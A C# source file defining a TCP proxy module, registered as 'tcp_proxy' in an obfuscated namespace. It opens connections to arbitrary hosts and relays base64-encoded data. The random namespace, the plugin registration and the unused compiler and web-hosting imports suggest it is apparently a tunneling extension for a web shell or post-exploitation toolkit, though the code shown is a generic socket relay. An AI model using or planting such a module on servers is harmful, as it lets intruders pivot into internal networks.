using System;
using System.Collections;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Net;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using System.Data;
using System.Data.Common;
using System.Drawing;
using System.Drawing.Imaging;
using System.IO.Compression;
using System.Net.Sockets;
using System.Security.Principal;
using System.CodeDom.Compiler;
using System.Security.Cryptography;
using System.Text.RegularExpressions;
using System.Web;
using System.Web.Hosting;
using System.Web.Caching;
using System.Xml;
using Microsoft.CSharp;
using Microsoft.Win32;

namespace Kx7Qm
{
    public sealed class TcpProxyModule
    {
        private static readonly Dictionary<string, TcpClient> CHANNELS = new Dictionary<string, TcpClient>();
        private static int counter = 0;

        public object connect(IDictionary<string, object> args)
        {
            string host = Util2.Str(args, new string[] { "host" }, "").Trim();
            int port = (int)Util2.Long(args, new string[] { "port" }, 0);
            int timeout = (int)Util2.Long(args, new string[] { "timeout" }, 10000);
            if (host.Length == 0 || port <= 0) return Util2.Err("host and port are required");
            try
            {
                TcpClient c = new TcpClient();
                IAsyncResult ar = c.BeginConnect(host, port, null, null);
                if (!ar.AsyncWaitHandle.WaitOne(timeout, false)) { c.Close(); return Util2.Err("connect timeout"); }
                c.EndConnect(ar);
                c.NoDelay = true;
                c.ReceiveTimeout = timeout;
                c.SendTimeout = timeout;
                string id;
                lock (CHANNELS)
                {
                    counter++;
                    id = "ch" + counter;
                    CHANNELS[id] = c;
                }
                Dictionary<string, object> o = new Dictionary<string, object>();
                o["success"] = true;
                o["channelId"] = id;
                return o;
            }
            catch (Exception ex)
            {
                return Util2.Err(host + ":" + port + " - " + ex.Message);
            }
        }

        private static TcpClient Get(string id)
        {
            lock (CHANNELS)
            {
                TcpClient c;
                return CHANNELS.TryGetValue(id ?? "", out c) ? c : null;
            }
        }

        public object send(IDictionary<string, object> args)
        {
            string id = Util2.Str(args, new string[] { "channelId" }, "");
            TcpClient c = Get(id);
            if (c == null) return Util2.Err("channel not found: " + id);
            try
            {
                byte[] data = Wb64.Decode(Util2.Str(args, new string[] { "data" }, ""));
                NetworkStream ns = c.GetStream();
                ns.Write(data, 0, data.Length);
                ns.Flush();
                Dictionary<string, object> o = new Dictionary<string, object>();
                o["success"] = true;
                o["bytesSent"] = data.Length;
                return o;
            }
            catch (Exception ex)
            {
                CloseQuiet(id);
                return Util2.Err(ex.Message);
            }
        }

        public object recv(IDictionary<string, object> args)
        {
            string id = Util2.Str(args, new string[] { "channelId" }, "");
            int timeout = (int)Util2.Long(args, new string[] { "timeout" }, 5000);
            int maxBytes = (int)Util2.Long(args, new string[] { "maxBytes" }, 65536);
            if (maxBytes <= 0 || maxBytes > 262144) maxBytes = 262144;
            TcpClient c = Get(id);
            if (c == null) return Util2.Err("channel not found: " + id);
            try
            {
                c.ReceiveTimeout = timeout;
                NetworkStream ns = c.GetStream();
                MemoryStream ms = new MemoryStream();
                byte[] buf = new byte[Math.Min(maxBytes, 65536)];
                bool eof = false;
                while (ms.Length < maxBytes)
                {
                    int want = (int)Math.Min(buf.Length, maxBytes - ms.Length);
                    int n;
                    try { n = ns.Read(buf, 0, want); }
                    catch (IOException) { break; }
                    if (n <= 0) { eof = true; break; }
                    ms.Write(buf, 0, n);
                    if (ms.Length >= maxBytes) break;
                    if (!ns.DataAvailable) break;
                }
                byte[] got = ms.ToArray();
                Dictionary<string, object> o = new Dictionary<string, object>();
                o["success"] = true;
                o["data"] = Wb64.Encode(got);
                o["bytesRead"] = got.Length;
                o["eof"] = eof;
                return o;
            }
            catch (Exception ex)
            {
                CloseQuiet(id);
                return Util2.Err(ex.Message);
            }
        }

        public object exchange(IDictionary<string, object> args)
        {
            return recv(args);
        }

        public object close(IDictionary<string, object> args)
        {
            CloseQuiet(Util2.Str(args, new string[] { "channelId" }, ""));
            Dictionary<string, object> o = new Dictionary<string, object>();
            o["success"] = true;
            return o;
        }

        public object list(IDictionary<string, object> args)
        {
            List<object> ids = new List<object>();
            lock (CHANNELS) { foreach (string k in CHANNELS.Keys) ids.Add(k); }
            Dictionary<string, object> o = new Dictionary<string, object>();
            o["success"] = true;
            o["channels"] = ids;
            return o;
        }

        private static void CloseQuiet(string id)
        {
            TcpClient c = null;
            lock (CHANNELS)
            {
                if (CHANNELS.ContainsKey(id)) { c = CHANNELS[id]; CHANNELS.Remove(id); }
            }
            if (c != null) { try { c.Close(); } catch (Exception) { } }
        }
    }

    public static class ExtEntry
    {
        public static void Register()
        {
            Runtime.RegisterModule("tcp_proxy", new TcpProxyModule());
        }
    }
}
